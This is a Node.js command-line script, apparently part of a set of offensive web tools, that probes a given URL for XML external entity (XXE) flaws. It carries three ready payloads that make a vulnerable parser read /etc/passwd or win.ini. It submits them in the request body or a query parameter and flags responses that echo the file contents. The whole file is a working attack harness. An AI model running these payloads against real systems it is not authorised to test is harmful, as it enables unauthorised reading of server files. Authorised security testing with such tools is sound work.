#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_xxe_scan.mjs — XXE 探测：向 XML 接口/参数提交外部实体载荷，检测文件读取回显
// 用法: node tools/attacks/web_xxe_scan.mjs <url> [--param x] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const args = process.argv.slice(2);
const url = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
let param = "";
const pi = args.indexOf("--param");
if (pi >= 0) param = args[pi + 1] || "";
if (!url) { console.error("用法: node tools/attacks/web_xxe_scan.mjs <url> [--param x] [--json]"); process.exit(2); }

const payloads = [
  {
    name: "file-read-passwd",
    xml: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>`,
    marker: /root:x:0:0:/,
  },
  {
    name: "file-read-win",
    xml: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root><data>&xxe;</data></root>`,
    marker: /\[fonts\]|\[extensions\]/i,
  },
  {
    name: "file-read-param",
    xml: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><root/>`,
    marker: /root:x:0:0:|failed to load external entity/i,
  },
];

const findings = [];
const attempts = [];
for (const p of payloads) {
  const tries = [];
  tries.push({ mode: "xml-body", url, init: { method: "POST", headers: { "user-agent": UA, "content-type": "application/xml" }, body: p.xml } });
  if (param) {
    const u = new URL(url);
    u.searchParams.set(param, p.xml);
    tries.push({ mode: "query:" + param, url: u.toString(), init: { method: "GET", headers: { "user-agent": UA } } });
  }
  for (const t of tries) {
    let status = 0, text = "";
    try {
      const res = await fetch(t.url, Object.assign({ redirect: "manual", signal: AbortSignal.timeout(12000) }, t.init));
      status = res.status;
      text = await res.text();
    } catch (e) { text = ""; }
    const hit = p.marker.test(text);
    attempts.push({ payload: p.name, mode: t.mode, status, len: text.length, hit });
    if (hit) findings.push({ type: "xxe", payload: p.name, mode: t.mode, status, evidence: (text.match(p.marker) || [""])[0].slice(0, 80) });
  }
}
const out = { url, param: param || null, tested: attempts.length, verdict: findings.length ? "xxe-suspect" : "no-finding", findings, attempts };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`XXE-SCAN ${url} tested=${attempts.length} findings=${findings.length}`);
  for (const f of findings) console.log(`  [HIT?] ${f.payload} via ${f.mode} -> ${f.evidence}`);
}
process.exit(0);
